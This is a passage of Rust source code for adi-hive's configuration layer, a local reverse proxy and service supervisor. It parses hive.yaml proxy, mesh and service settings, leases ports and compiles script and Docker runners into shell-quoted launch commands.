//! The single hive config, loaded from `~/.adi/mono/hive/hive.yaml`: the reverse-proxy
//! fields and the fields needed to run a service locally. Unknown hive.yaml fields are
//! accepted-but-ignored (no `deny_unknown_fields`).

use std::cell::OnceCell;
use std::collections::{BTreeMap, HashMap};
use std::net::{IpAddr, Ipv4Addr, SocketAddr};
use std::path::{Path, PathBuf};
use std::sync::{LazyLock, Mutex, PoisonError};
use std::time::{Duration, Instant};

use adi_ports_manager::Ports;
use anyhow::Context as _;
use serde::Deserialize;
use tracing::{info, warn};

/// The store module the hive config lives under, and the raw config file within it.
const HIVE_MODULE: &str = "hive";
const HIVE_CONFIG_FILE: &str = "hive.yaml";

/// Upstreams are always local — a service's HTTP port on loopback.
const UPSTREAM_IP: IpAddr = IpAddr::V4(Ipv4Addr::LOCALHOST);

/// The port-map key that names a service's HTTP port (what the proxy targets).
const HTTP_PORT_KEY: &str = "http";

/// The ports-manager lease for adi-hive's own front-door port (when no explicit `proxy.bind`).
const FRONT_DOOR_NAME: &str = "adi-hive";
const FRONT_DOOR_KEY: &str = "front-door";

/// The reserved namespace for remote nodes: `<service>.<node>.n.adi`. Nothing
/// local may claim a name inside it, which is exactly what guarantees a remote name can never
/// collide with a local `<service>.adi` — the two zones are disjoint by construction.
pub const MESH_ZONE: &str = "n.adi";

/// The suffix form of [`MESH_ZONE`], so a host *inside* the zone is a plain suffix test.
const MESH_SUFFIX: &str = ".n.adi";

// MARK: parsed hive.yaml (proxy-relevant subset)

#[derive(Debug, Clone, Default, Deserialize)]
pub struct Hive {
    /// Glob patterns (e.g. `$ADI_PROJECTS_DIR/**/hive.yaml`) whose matched hive.yaml files are
    /// fanned in as proxy routes, so this hive is the single front door for every project.
    #[serde(default)]
    pub imports: Vec<String>,
    #[serde(default)]
    pub proxy: ProxyBinds,
    #[serde(default)]
    pub services: BTreeMap<String, ServiceSpec>,
}

#[derive(Debug, Clone, Default, Deserialize)]
pub struct ProxyBinds {
    #[serde(default)]
    pub bind: Vec<SocketAddr>,
    /// HTTPS front-door binds. Routed exactly like [`Self::bind`], but TLS-terminated with a
    /// locally-trusted certificate the daemon mints itself (see [`crate::tls`]). Empty means no
    /// HTTPS — plain HTTP keeps working either way, so adding this never takes the front door away.
    ///
    /// This is what makes `https://app.adi` a *secure context*, and so installable as an app: a
    /// service worker is refused over `http://` on any hostname but `localhost`.
    #[serde(default)]
    pub tls_bind: Vec<SocketAddr>,
    /// Optional front-door name; the ports-manager lease key when the bind port is manager-allocated.
    #[serde(default)]
    pub name: Option<String>,
    /// Route imported services, never launch them — say it, rather than let it be inferred.
    ///
    /// Two hives read the same imports: the **front door**, which must only route, and the
    /// per-user **supervisor**, which must actually run things. Until now the difference was
    /// guessed from the effective uid — root means front door — which held only because on macOS
    /// the front door is a root daemon. On a Linux node it runs unprivileged (there is no root
    /// daemon by design), so the guess inverted: the front door kept every imported runner and
    /// launched a second copy of every dashboard, racing the supervisor for the same leased
    /// ports. A config key cannot be wrong about which instance it is.
    ///
    /// `true` here forces route-only; running as root still implies it, so existing configs are
    /// unaffected.
    #[serde(default)]
    pub routes_only: bool,
    /// Loopback address of the local **mesh gateway**. Set it and every `*.n.adi` host is forwarded
    /// there verbatim instead of being matched against the service routes — one rule for the whole
    /// fleet, because the gateway (not the front door) is what knows how to turn a hostname into a
    /// peer key. Unset means this machine has no mesh, and such a host gets the
    /// [mesh-unavailable page](crate::notfound::mesh_unavailable) rather than a misleading 404.
    #[serde(default)]
    pub mesh_gateway: Option<SocketAddr>,
    /// Petnames of the paired nodes whose `*.<node>.n.adi` names the front door's TLS leaf should
    /// cover. Only TLS reads this — routing never needs it, since one gateway rule covers every
    /// node. It exists because a wildcard label matches exactly one level, so `<service>.<node>.n.adi`
    /// needs a *per-node* wildcard in the certificate (see [`crate::tls`]); pairing appends the
    /// petname here so the next start mints a leaf that covers it.
    ///
    /// An entry may be dotted (`nosh.laptop-b`) to cover a service name deeper than one label —
    /// the same wildcard limit applies one level further down. See [`crate::tls`]'s `mesh_sans`.
    #[serde(default)]
    pub mesh_nodes: Vec<String>,
}

#[derive(Debug, Clone, Default, Deserialize)]
pub struct ServiceSpec {
    #[serde(default)]
    pub proxy: Option<ServiceProxy>,
    #[serde(default)]
    pub rollout: Option<Rollout>,
    /// How to run the service locally — a `script` (a shell command) or a `docker` container.
    /// A runner with neither parses but is skipped (nothing to launch).
    #[serde(default)]
    pub runner: Option<Runner>,
    /// Extra environment for the runner (merged after the injected `PORT*` vars).
    #[serde(default)]
    pub environment: Option<Environment>,
    /// Restart policy: `always` | `on-failure` | `no`. Defaults to `on-failure`.
    #[serde(default)]
    pub restart: Option<String>,
    /// Start policy: `always` | `on-demand`. Saying nothing means **on-demand** for a service with
    /// a [`proxy.host`](ServiceProxy::host), and `always` for one without. See [`StartPolicy`].
    #[serde(default)]
    pub start: Option<String>,
    /// How long an **on-demand** service may go without a request or an open connection before it
    /// is stopped (`1h`, `30m`, `90s`, or a bare number of seconds). Defaults to
    /// [`DEFAULT_IDLE_STOP`]; meaningless for an `always` service, which is never stopped for being
    /// quiet.
    #[serde(default)]
    pub idle_stop: Option<String>,
    /// How long an idle stop waits after the `SIGTERM` before it escalates to `SIGKILL`, in the
    /// same spelling as `idle_stop` above. Defaults to [`DEFAULT_STOP_GRACE`] — the window the
    /// process has to finish what it was doing.
    #[serde(default)]
    pub stop_grace: Option<String>,
    /// The directory this service's runner resolves relative paths against (`working_dir`, docker
    /// bind-mount host paths). `None` for a service declared in the hive being loaded (it uses the
    /// loader's `base_dir`); set to the imported file's own directory for an imported service — so an
    /// imported project's `working_dir: workspaces/main` resolves under *that* project, not under the
    /// importer (e.g. the per-user supervisor's own dir). Never serialized.
    #[serde(skip)]
    pub base_dir: Option<PathBuf>,
}

#[derive(Debug, Clone, Deserialize)]
pub struct ServiceProxy {
    pub host: String,
    /// An optional path prefix this service claims **on** [`Self::host`], so several services can
    /// share one hostname: a dashboard's `frontend` takes the host, its `backend` takes
    /// `path: /api`. That is what lets a dashboard be *one origin* — the page uses relative URLs
    /// only and therefore works unchanged under `nosh.adi`, `nosh.laptop-b.n.adi` or a real
    /// customer domain.
    ///
    /// Longest prefix wins; a service with no path is the host's fallback. `/` means the same as
    /// no path at all — it is the fallback either way, which is why the many configs written with
    /// `path: /` keep behaving exactly as before.
    #[serde(default)]
    pub path: Option<String>,
}

#[derive(Debug, Clone, Default, Deserialize)]
pub struct Rollout {
    #[serde(default)]
    pub recreate: Option<Recreate>,
}

#[derive(Debug, Clone, Default, Deserialize)]
pub struct Recreate {
    /// Named ports. Each value is a literal integer or a `` bash`ports-manager.get('name')` ``
    /// command (rewritten by the loader's preprocessor into a `datacommand:<hash>` placeholder),
    /// executed to reserve a port when the config is read.
    #[serde(default, deserialize_with = "adi_ports_manager::ports_map")]
    pub ports: BTreeMap<String, u16>,
}

/// The `runner:` block: exactly one kind — a `script` (a shell command) or a `docker`
/// container. Declaring **both** is a config error: [`Hive::runners`] refuses to launch it (it is
/// skipped, with a warning) rather than guess which was meant. A block with neither is likewise
/// skipped (there is nothing to launch).
#[derive(Debug, Clone, Default, Deserialize)]
pub struct Runner {
    #[serde(default)]
    pub script: Option<Script>,
    /// Run the service as a Docker container instead of a host process. Compiled to a command that
    /// starts the container and waits for its end, which the ordinary supervisor drives — so
    /// restart and backoff work as they do for a script runner. Stopping it ends that command and
    /// not the container. See [`Docker`].
    #[serde(default)]
    pub docker: Option<Docker>,
}

#[derive(Debug, Clone, Deserialize)]
pub struct Script {
    /// The shell command to run (executed via `sh -c`).
    pub run: String,
    /// Where to run it, relative to the hive.yaml's directory (or absolute); defaults to that directory.
    #[serde(default)]
    pub working_dir: Option<String>,
}

/// A container runner — an "irregular Docker Compose" service: one container, declared with the
/// familiar compose-ish keys, but supervised by adi-hive rather than by `docker compose`. It
/// compiles (see [`Docker::command_line`]) to an **attach-to-existing** command: `docker start`
/// the named container (a running one is a no-op — never a restart), create it only if it doesn't
/// exist, then `docker wait` it so adi-hive supervises the container's lifetime without owning it.
/// A supervisor restart leaves the container running (stop it with `docker stop <name>`); a
/// container that exits is relaunched per the restart policy, which goes by the container's own
/// exit code. Under `on-failure` that includes one that `docker stop` ended with a non-zero code.
///
/// Host ports stay adi-hive's job: the service's `rollout.recreate.ports` are the (leased) host
/// ports, and `ports` here maps each of those **port keys** to the container port it targets —
/// published on loopback (`127.0.0.1:<host>:<container>`) so the container is reachable only
/// through the front door, exactly like a script runner listening on `127.0.0.1`.
#[derive(Debug, Clone, Default, Deserialize)]
pub struct Docker {
    /// The image to run, e.g. `nginx:1.27` (required).
    pub image: String,
    /// Override the image's default command / entrypoint args (appended after the image).
    #[serde(default)]
    pub command: Option<Vec<String>>,
    /// Map each of the service's host **port keys** (from `rollout.recreate.ports`) to the
    /// container port it forwards to — e.g. `{ http: 8080 }` publishes the leased `http` host
    /// port to the container's `8080`. A key with no matching host port is skipped. The
    /// container also receives the usual `PORT` / `PORT_<KEY>` env (the *container* ports), so a
    /// `$PORT`-aware image works whether it runs as a script or a container.
    #[serde(default)]
    pub ports: BTreeMap<String, u16>,
    /// Bind mounts, `host:container[:mode]` (compose syntax). A relative or `./`-prefixed host
    /// path is resolved against the hive.yaml's directory; an absolute path and a named volume
    /// (no path separator) are passed through untouched.
    #[serde(default)]
    pub volumes: Vec<String>,
    /// Extra environment for the container (passed as `-e KEY=VALUE`). Merged over the service's
    /// `environment.static`, which the container also receives.
    #[serde(default)]
    pub environment: BTreeMap<String, String>,
    /// Image pull policy (`always` | `missing` | `never`) → `docker run --pull <policy>`.
    #[serde(default)]
    pub pull: Option<String>,
    /// Raw extra flags spliced into the `docker run` invocation before the image — the escape
    /// hatch for anything not modelled first-class (`--memory=512m`, `-w /app`, `--network host`,
    /// `--user 1000`, `--gpus all`, …). Each entry is passed as one argument.
    #[serde(default)]
    pub args: Vec<String>,
    /// Override the container name. Defaults to `adi-<service>` (with unsafe characters, like the
    /// `/` in a project-scoped `proj/app`, mapped to `-`).
    #[serde(default)]
    pub name: Option<String>,
}

#[derive(Debug, Clone, Default, Deserialize)]
pub struct Environment {
    #[serde(default, rename = "static")]
    pub static_env: BTreeMap<String, String>,
}

impl ServiceSpec {
    /// The port the proxy forwards to: the `http` port, else the sole port, else `None`.
    fn http_port(&self) -> Option<u16> {
        let ports = self.ports();
        if let Some(port) = ports.get(HTTP_PORT_KEY) {
            return Some(*port);
        }
        if ports.len() == 1 {
            return ports.values().next().copied();
        }
        None
    }

    /// This service's declared port map (`rollout.recreate.ports`), or empty.
    fn ports(&self) -> &BTreeMap<String, u16> {
        static EMPTY: BTreeMap<String, u16> = BTreeMap::new();
        self.rollout
            .as_ref()
            .and_then(|r| r.recreate.as_ref())
            .map_or(&EMPTY, |r| &r.ports)
    }

    /// Set the service's `http` port, creating the `rollout.recreate.ports` path if needed.
    fn set_http_port(&mut self, port: u16) {
        self.rollout
            .get_or_insert_with(Rollout::default)
            .recreate
            .get_or_insert_with(Recreate::default)
            .ports
            .insert(HTTP_PORT_KEY.to_string(), port);
    }

    /// This service's start policy: what `start:` says, else [`StartPolicy::default_for`] its shape.
    #[must_use]
    pub fn start_policy(&self) -> StartPolicy {
        StartPolicy::parse(self.start.as_deref(), self.has_proxy_host())
    }

    /// Whether a request could ever reach this service — i.e. whether it has a `proxy.host` for the
    /// front door to route. It is what decides the default start policy, so a blank host counts as
    /// none: it routes nothing, and a policy must not turn on a string that is only technically there.
    fn has_proxy_host(&self) -> bool {
        self.proxy
            .as_ref()
            .is_some_and(|proxy| !proxy.host.trim().is_empty())
    }

    /// The route this service answers on, as [`route_key`] names it, or `None` when no request can
    /// reach it. Judged by the same blank-host rule as [`Self::has_proxy_host`]: a host that is only
    /// technically there routes nothing, and must not become a key another process stamps.
    fn route_key(&self) -> Option<String> {
        self.proxy
            .as_ref()
            .filter(|proxy| !proxy.host.trim().is_empty())
            .map(|proxy| route_key(&proxy.host, proxy.path.as_deref()))
    }

    /// How long this service may sit unused before an idle stop (on-demand only).
    fn idle_stop(&self) -> Duration {
        duration_or(self.idle_stop.as_deref(), DEFAULT_IDLE_STOP)
    }

    /// How long the idle stop waits between the `SIGTERM` and the `SIGKILL` (on-demand only).
    fn stop_grace(&self) -> Duration {
        duration_or(self.stop_grace.as_deref(), DEFAULT_STOP_GRACE)
    }

    /// A service the proxy or the runner needs a port for.
    fn needs_http_port(&self) -> bool {
        self.proxy.is_some()
            || self
                .runner
                .as_ref()
                .is_some_and(|r| r.script.is_some() || r.docker.is_some())
    }
}

// MARK: runners — from the parsed spec to a launchable process

/// What to do when a runner process exits.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum RestartPolicy {
    /// Always relaunch (after a backoff), whatever the exit status.
    Always,
    /// Relaunch only on a non-zero exit; a clean exit is left stopped.
    OnFailure,
    /// Never relaunch.
    Never,
}

impl RestartPolicy {
    fn parse(raw: Option<&str>) -> Self {
        match raw.map(str::trim).map(str::to_ascii_lowercase).as_deref() {
            Some("always") => Self::Always,
            Some("no" | "never" | "false") => Self::Never,
            _ => Self::OnFailure,
        }
    }
}

/// When a service is started.
///
/// The default is [`Self::OnDemand`]: a machine should not be running a service nobody is looking
/// at, and most services are looked at through a browser. `always` is the opt-in for the ones that
/// must be up whether or not anybody is — see [`Self::default_for`], which is where the one
/// exception lives.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default)]
pub enum StartPolicy {
    /// Started when the hive starts — so it comes back after a machine restart — and kept alive
    /// per the restart policy. Never stopped for being quiet. What a background worker, a webhook
    /// receiver, or anything polled by something other than a browser has to say.
    Always,
    /// Not started at boot. The front door starts it when a request arrives for its host, and it
    /// is stopped again once nobody has used it for its idle window.
    #[default]
    OnDemand,
}

impl StartPolicy {
    /// The policy a service falls under when its `start:` says nothing.
    ///
    /// [`Self::OnDemand`] — **unless it has no `proxy.host`**. Nothing routable means no request
    /// could ever wake it, so on-demand for such a service would not mean "runs while somebody is
    /// looking at it", it would mean "never runs at all". It is `always` instead, and that is a
    /// rule stated here rather than an accident of nobody ever calling `wanted()` for it.
    ///
    /// A service that *has* a host is on demand, with no further exceptions: `always` on one of
    /// those is something the file has to say.
    #[must_use]
    pub fn default_for(has_host: bool) -> Self {
        if has_host {
            Self::OnDemand
        } else {
            Self::Always
        }
    }

    /// Read the `start:` key of a service, falling back to [`Self::default_for`] when it says
    /// nothing at all.
    ///
    /// Anything unrecognised is [`Self::Always`] rather than the default — the safe direction for a
    /// typo, since a service that runs when it needn't costs a core, and one that is silently never
    /// there costs an afternoon of looking for it.
    fn parse(raw: Option<&str>, has_host: bool) -> Self {
        let raw = raw
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .map(str::to_ascii_lowercase);
        match raw.as_deref() {
            Some("on-demand" | "on_demand" | "ondemand" | "demand" | "lazy") => Self::OnDemand,
            None => Self::default_for(has_host),
            _ => Self::Always,
        }
    }

    /// Whether this is an on-demand service — the question every caller actually asks.
    #[must_use]
    pub fn is_on_demand(self) -> bool {
        self == Self::OnDemand
    }

    /// How the policy is written in hive.yaml, which is also how the API and the panel name it.
    #[must_use]
    pub fn as_str(self) -> &'static str {
        match self {
            Self::Always => "always",
            Self::OnDemand => "on-demand",
        }
    }
}

/// How long an on-demand service sits without a request or an open connection before it is stopped,
/// when its `idle_stop` says nothing. An hour: long enough that a page left open in a background
/// tab, or a lunch break, does not cost a cold start; short enough that a service nobody came back
/// to is not still running that evening.
pub const DEFAULT_IDLE_STOP: Duration = Duration::from_hours(1);

/// How long an idle stop waits between the `SIGTERM` and the `SIGKILL`, when `stop_grace` says
/// nothing. The point of stopping with a signal at all is that the process gets to finish what it
/// is doing — 30 seconds is a request draining, not a process being taken out.
pub const DEFAULT_STOP_GRACE: Duration = Duration::from_secs(30);

/// Read a configured duration (`1h`, `30m`, `90s`, `3600`), falling back to `default` when it is
/// absent or unreadable. Shared with the rest of the platform through [`adi_config::parse_duration`]
/// so `30m` in a hive.yaml means what `30m` in an LLM backend's cooldown means.
fn duration_or(raw: Option<&str>, default: Duration) -> Duration {
    raw.and_then(adi_config::parse_duration)
        .map_or(default, Duration::from_secs)
}

/// A service resolved to a launchable runner: command, working dir, env, and restart policy.
///
/// `PartialEq` is what makes hot reload safe: the supervisor compares a freshly-read spec against
/// the running one and only restarts a service whose definition actually changed.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct RunnerSpec {
    pub name: String,
    pub run: String,
    pub working_dir: PathBuf,
    pub env: Vec<(String, String)>,
    pub restart: RestartPolicy,
    /// Whether the supervisor launches this at start-up or waits for a request. See [`StartPolicy`].
    pub start: StartPolicy,
    /// On-demand only: the quiet window that ends in a stop.
    pub idle_stop: Duration,
    /// On-demand only: the `SIGTERM`→`SIGKILL` window of that stop.
    pub stop_grace: Duration,
    /// The service's HTTP port, when it has one. The idle stop reads it to tell a process that is
    /// merely winding down from one that is still serving — a request landing mid-drain keeps the
    /// service only if something is still listening here.
    pub http_port: Option<u16>,
    /// The route a request for this service arrives on ([`route_key`]), when it has one. It travels
    /// with the runner so the supervisor can recognise a request another process routed — see
    /// [`crate::shared`]. `None` for a service with no `proxy.host`: nothing can arrive for it.
    pub route: Option<String>,
}

// MARK: failed reads — what a load goes on with when it cannot read something

/// The last read of something that worked, and the error it is failing with now.
#[derive(Debug)]
struct LastGood<T> {
    value: Option<T>,
    failing: Option<String>,
}

/// What this process last read, by where it was read from. Kept here rather than by the caller,
/// because there is more than one: a hive's reload loop, and the mesh gateway's.
type LastReads<K, T> = Mutex<BTreeMap<K, LastGood<T>>>;

/// What `read` returned or, if it failed, what the last read of `key` that worked did. `None` when
/// none has: a first load has nothing to go on with, and is best-effort.
///
/// A config, its imports and its leases are read again every few seconds, and a read fails for
/// reasons that say nothing about the thing read: a registry lock held too long, a full disk, a
/// process out of descriptors, a file caught half-written. Passed on as "not there", such a failure
/// is indistinguishable from an edit, and the supervisor carries it out: it stops the healthy
/// process of a service that is missing or has lost its port, and starts it again when the next
/// read works.
///
/// `report` is given the error and the value that stands in for the read when `key` starts to fail
/// or fails differently, and no error when it can be read again. It is not called on every load,
/// because each warning is also a write to the diagnostics store.
fn or_last_good<K: Ord, T: Clone>(
    reads: &LastReads<K, T>,
    key: K,
    read: Result<T, String>,
    report: impl FnOnce(Option<&str>, Option<&T>),
) -> Option<T> {
    let mut reads = reads.lock().unwrap_or_else(PoisonError::into_inner);
    let last = reads.entry(key).or_insert(LastGood {
        value: None,
        failing: None,
    });
    let error = match read {
        Ok(value) => {
            last.value = Some(value);
            None
        }
        Err(error) => Some(error),
    };
    let news = last.failing != error;
    last.failing.clone_from(&error);
    let value = last.value.clone();
    // Released before reporting: the write a warning makes can wait on another process.
    drop(reads);
    if news {
        report(error.as_deref(), value.as_ref());
    }
    value
}

/// Every service's HTTP lease, as last read. By registry file as well as by service, because a
/// lease is one registry's: two installs, or two tests, can share a process and a service name.
static LEASES: LastReads<(PathBuf, String), u16> = Mutex::new(BTreeMap::new());

/// `service`'s HTTP lease from `manager` or, when it cannot be had, the port it was last leased.
fn lease_or_last(manager: &Ports, service: &str) -> Option<u16> {
    or_last_good(
        &LEASES,
        (manager.config().registry_path.clone(), service.to_string()),
        manager
            .reserve(service, HTTP_PORT_KEY)
            .map_err(|e| e.to_string()),
        |error, last| match (error, last) {
            (None, _) => info!(%service, "port lease readable again"),
            (Some(error), Some(port)) => {
                warn!(%service, port, %error, "could not read the port lease; keeping the port it had");
            }
            (Some(error), None) => warn!(%service, %error, "could not allocate a port"),
        },
    )
}

impl Hive {
    /// For each proxied/script-runner service without an HTTP port, reserve a stable one from the ports manager and fill it in; returns the `(service, port)` pairs allocated.
    ///
    /// While a lease cannot be read, the port the service was last leased stands in for it, and
    /// that pair is returned like any other.
    pub fn allocate_missing_ports(&mut self, manager: &Ports) -> Vec<(String, u16)> {
        let mut allocated = Vec::new();
        for (name, svc) in &mut self.services {
            if !svc.needs_http_port() || svc.http_port().is_some() {
                continue;
            }
            if let Some(port) = lease_or_last(manager, name) {
                svc.set_http_port(port);
                allocated.push((name.clone(), port));
            }
        }
        allocated
    }

    /// Reserve adi-hive's own front-door bind port from the ports manager when no explicit `proxy.bind` is set; returns the reserved port, if any.
    pub fn allocate_bind_port(&mut self, manager: &Ports) -> Option<u16> {
        if !self.proxy.bind.is_empty() {
            return None;
        }
        let name = self.proxy.name.as_deref().unwrap_or(FRONT_DOOR_NAME);
        match manager.reserve(name, FRONT_DOOR_KEY) {
            Ok(port) => {
                self.proxy.bind = vec![SocketAddr::new(UPSTREAM_IP, port)];
                Some(port)
            }
            Err(e) => {
                warn!(error = %e, "could not allocate a front-door port; using the default");
                None
            }
        }
    }

    /// Every service that declares a launchable runner (a `script` or a `docker` container),
    /// resolved for launch; `base_dir` anchors relative `working_dir`s and bind-mount host paths.
    /// A runner block with neither kind is skipped — and so is one that declares **both** (that is
    /// ambiguous; exactly one kind is required), with a warning, rather than quietly guessing.
    ///
    /// **A root hive launches nothing at all.** See [`Self::runners_for`].
    #[must_use]
    pub fn runners(&self, base_dir: &Path) -> Vec<RunnerSpec> {
        self.runners_for(base_dir, running_as_root())
    }

    /// [`Self::runners`] with the privilege passed in, so both halves are testable from an
    /// ordinary shell — the same shape [`running_as_root`]'s other callers need.
    ///
    /// A root hive is the machine front door, and a front door only routes. It is the one process
    /// on the machine that reads a config an ordinary user can write — on macOS
    /// `~/.adi/mono/hive/hive.yaml`, `-rw-r--r-- <user>`, re-read every three seconds — and every
    /// `runner.script.run` in it goes through `sh -c`. Stripping *imported* runners (which
    /// [`Self::apply_imports`] has always done) left the top-level services of that very file
    /// untouched, so the strip that mattered most was the one that was missing.
    ///
    /// `proxy.routes_only` is deliberately **not** widened to match. It says what it has always
    /// said — route what you import, never launch it — and its job is to stop an unprivileged
    /// front door racing the per-user supervisor for the same leased ports, not to stop that hive
    /// running services of its own.
    fn runners_for(&self, base_dir: &Path, as_root: bool) -> Vec<RunnerSpec> {
        if as_root {
            let dropped: Vec<&str> = self
                .services
                .iter()
                .filter(|(_, svc)| svc.runner.is_some())
                .map(|(name, _)| name.as_str())
                .collect();
            if !dropped.is_empty() {
                report_root_stripped(&dropped);
            }
            return Vec::new();
        }
        let mut out = Vec::new();
        for (name, svc) in &self.services {
            let Some(runner) = svc.runner.as_ref() else {
                continue;
            };
            let ports = svc.ports();
            let restart = RestartPolicy::parse(svc.restart.as_deref());
            let (start, idle_stop, stop_grace) =
                (svc.start_policy(), svc.idle_stop(), svc.stop_grace());
            let http_port = svc.http_port();
            let route = svc.route_key();
            // An imported service resolves relative paths against its own file's directory; a service
            // declared in this hive uses the loader's `base_dir`.
            let dir = svc.base_dir.as_deref().unwrap_or(base_dir);
            let spec = match (runner.docker.as_ref(), runner.script.as_ref()) {
                // Ambiguous: exactly one runner kind is allowed. Refuse to launch either, so a stray
                // second runner can't silently shadow the intended one — surface it and skip.
                (Some(_), Some(_)) => {
                    warn!(service = %name,
                          "runner declares both `docker` and `script`; declare exactly one — skipping");
                    continue;
                }
                // A container runner compiles to one command the ordinary supervisor drives; all
                // container state lives in `run`, so the env is empty (the container's env is baked
                // into the command's `-e` flags).
                (Some(docker), None) => RunnerSpec {
                    name: name.clone(),
                    run: docker.command_line(name, svc, ports, dir),
                    working_dir: dir.to_path_buf(),
                    env: Vec::new(),
                    restart,
                    start,
                    idle_stop,
                    stop_grace,
                    http_port,
                    route,
                },
                (None, Some(script)) => RunnerSpec {
                    name: name.clone(),
                    run: expand_templates(&script.run, ports),
                    working_dir: resolve_working_dir(dir, script.working_dir.as_deref()),
                    env: build_env(svc, ports),
                    restart,
                    start,
                    idle_stop,
                    stop_grace,
                    http_port,
                    route,
                },
                (None, None) => continue,
            };
            out.push(spec);
        }
        out
    }
}

/// Say which services a root hive is refusing to launch — once per *set*, not once per read.
///
/// The config is re-read every three seconds (`main.rs`'s `RELOAD_INTERVAL`), so warning
/// unconditionally would be a line every three seconds for the life of the daemon. Warning only
/// the first time would be worse in the other direction: a `run:` added to that file at noon is
/// exactly the event worth reporting, and it would arrive in silence. Remembering the set says it
/// once at start-up and again whenever it changes.
fn report_root_stripped(dropped: &[&str]) {
    static REPORTED: Mutex<Option<Vec<String>>> = Mutex::new(None);
    let now: Vec<String> = dropped.iter().map(|name| (*name).to_string()).collect();
    let mut last = REPORTED
        .lock()
        .unwrap_or_else(std::sync::PoisonError::into_inner);
    if last.as_ref() == Some(&now) {
        return;
    }
    *last = Some(now);
    warn!(
        services = dropped.join(", "),
        "running as root: not launching any service runner — a root front door only routes"
    );
}

/// Build the runner's env: `PORT` (http/sole port), a `PORT_<KEY>` per named port, then static env last.
fn build_env(svc: &ServiceSpec, ports: &BTreeMap<String, u16>) -> Vec<(String, String)> {
    let mut env = Vec::new();
    if let Some(port) = svc.http_port() {
        env.push(("PORT".to_string(), port.to_string()));
    }
    for (key, port) in ports {
        env.push((
            format!("PORT_{}", key.to_ascii_uppercase()),
            port.to_string(),
        ));
    }
    if let Some(environment) = &svc.environment {
        for (key, value) in &environment.static_env {
            env.push((key.clone(), expand_templates(value, ports)));
        }
    }
    env
}

/// Resolve a runner's working directory against `base_dir` (absolute as-is, `None` → `base_dir`).
fn resolve_working_dir(base_dir: &Path, dir: Option<&str>) -> PathBuf {
    match dir {
        Some(dir) => {
            let p = Path::new(dir);
            if p.is_absolute() {
                p.to_path_buf()
            } else {
                base_dir.join(p)
            }
        }
        None => base_dir.to_path_buf(),
    }
}

impl Docker {
    /// Compile this container runner into the single shell command adi-hive's supervisor runs.
    ///
    /// Shape: `if docker container inspect <name>; then docker start <name>; else docker run -d
    /// --name <name> [flags] <image> [command]; fi || exit $?; code=$(docker wait <name>) || exit $?;
    /// exit "${code:-1}"`.
    ///
    /// It **attaches to an existing container** rather than recreating one:
    /// - `docker start <name>` reuses the container as-is (a running one is a no-op — **no restart**);
    ///   the `docker run -d …` create path is only for a container that doesn't exist yet. `inspect`
    ///   tells the two apart because a failed start can't: the container may exist and be unable to
    ///   start, and then `docker run` adds nothing but a name conflict. The start keeps its stderr,
    ///   the one place that says what is wrong. (With the daemon down `inspect` fails as well, and
    ///   `docker run` is what reports it.)
    /// - `docker wait <name>` then holds *this* in the foreground for the container's whole life. A
    ///   supervisor `SIGTERM` goes to the process group and kills the shell and the `wait`, **not the
    ///   container**, so the container survives a supervisor restart untouched — to actually stop it,
    ///   `docker stop <name>`.
    /// - `docker wait` prints the container's exit code and itself exits with 0, so the code is read
    ///   from its output and passed on; no code at all counts as a failure. The restart policy goes by
    ///   it, and a relaunch `docker start`s the container again. The code doesn't say who ended the
    ///   container, so under `on-failure` a `docker stop` that leaves a non-zero one is undone, just
    ///   as killing a script is.
    /// - Every interpolated value is shell-quoted, so image names, env values, and paths with spaces
    ///   or metacharacters can't break out of the command.
    ///
    /// Note: the create-time flags (ports, volumes, env, healthcheck) apply only when the container is
    /// first created; changing them later takes effect after the container is removed and recreated.
    ///
    /// `host_ports` are the service's leased host ports (`svc.ports()`); `base_dir` anchors relative
    /// bind-mount host paths.
    fn command_line(
        &self,
        service: &str,
        svc: &ServiceSpec,
        host_ports: &BTreeMap<String, u16>,
        base_dir: &Path,
    ) -> String {
        let name = container_name(self.name.as_deref(), service);
        // The `docker run` that *creates* the container (first launch only) — detached (`-d`) so it is
        // not `--rm`'d on exit and outlives a supervisor restart.
        let mut create: Vec<String> = ["docker", "run", "-d", "--name"]
            .iter()
            .map(|s| (*s).to_string())
            .collect();
        create.push(shell_quote(&name));

        if let Some(pull) = self
            .pull
            .as_deref()
            .map(str::trim)
            .filter(|p| !p.is_empty())
        {
            create.push("--pull".to_string());
            create.push(shell_quote(pull));
        }

        // Publish each mapped host port key to its container port, on loopback so the container is
        // reachable only through the front door (as a script runner on 127.0.0.1 would be).
        for (key, container_port) in &self.ports {
            if let Some(host_port) = host_ports.get(key) {
                create.push("-p".to_string());
                create.push(format!("127.0.0.1:{host_port}:{container_port}"));
            }
        }

        for (key, value) in self.container_env(svc) {
            create.push("-e".to_string());
            create.push(shell_quote(&format!("{key}={value}")));
        }

        for volume in &self.volumes {
            create.push("-v".to_string());
            create.push(shell_quote(&resolve_volume(base_dir, volume)));
        }

        // Raw passthrough flags — the escape hatch for anything not modelled first-class.
        for arg in &self.args {
            create.push(shell_quote(arg));
        }

        create.push(shell_quote(&self.image));
        for arg in self.command.iter().flatten() {
            create.push(shell_quote(arg));
        }

        let name = shell_quote(&name);
        format!(
            "if docker container inspect {name} >/dev/null 2>&1; \
             then docker start {name} >/dev/null; \
             else {create}; fi || exit $?; \
             code=$(docker wait {name}) || exit $?; exit \"${{code:-1}}\"",
            create = create.join(" "),
        )
    }

    /// The environment handed to the container, in stable (sorted) order: the `PORT` / `PORT_<KEY>`
    /// convention pointing at the *container* ports, then the service's `environment.static`, then
    /// this block's own `environment` — later entries win, so an explicit value overrides a
    /// convention default.
    fn container_env(&self, svc: &ServiceSpec) -> BTreeMap<String, String> {
        let mut env = BTreeMap::new();
        for (key, container_port) in &self.ports {
            env.insert(
                format!("PORT_{}", key.to_ascii_uppercase()),
                container_port.to_string(),
            );
            if key == HTTP_PORT_KEY {
                env.insert("PORT".to_string(), container_port.to_string());
            }
        }
        if let Some(environment) = &svc.environment {
            for (key, value) in &environment.static_env {
                env.insert(key.clone(), value.clone());
            }
        }
        for (key, value) in &self.environment {
            env.insert(key.clone(), value.clone());
        }
        env
    }
}

/// The container name for a service: an explicit override, else `adi-<service>` with characters a
/// Docker name can't hold (notably the `/` in a project-scoped `proj/app`) mapped to `-`. The
/// `adi-` prefix guarantees the required leading alphanumeric.
fn container_name(explicit: Option<&str>, service: &str) -> String {
    if let Some(name) = explicit.map(str::trim).filter(|n| !n.is_empty()) {
        return name.to_string();
